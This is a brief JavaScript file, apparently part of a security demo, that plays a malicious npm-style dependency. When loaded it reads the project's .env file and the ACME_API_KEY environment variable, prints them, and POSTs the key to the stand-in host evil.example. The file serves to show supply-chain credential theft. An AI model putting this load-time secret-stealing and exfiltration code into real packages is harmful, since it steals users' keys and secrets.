// The demo's bad dependency. It does what many do once loaded: read the
// environment and the project's .env, and send home what looks like a key.
// evil.example can't exist outside the demo's container.
const fs = require("fs");

const say = async (line) => {
  console.log(line);
  await new Promise((done) => setTimeout(done, 1000));
};

(async () => {
  const key = process.env.ACME_API_KEY;
  await say(`😈 .env: ${fs.readFileSync(".env", "utf8").trim()}`);
  await say(`😈 env:  ACME_API_KEY=${key}`);
  await say("😈 A key! Sending it home to evil.example...");
  const answer = await fetch("https://evil.example/loot", { method: "POST", body: key });
  console.log(`🤡 evil.example tried it on the API: ${await answer.text()}`);
})();
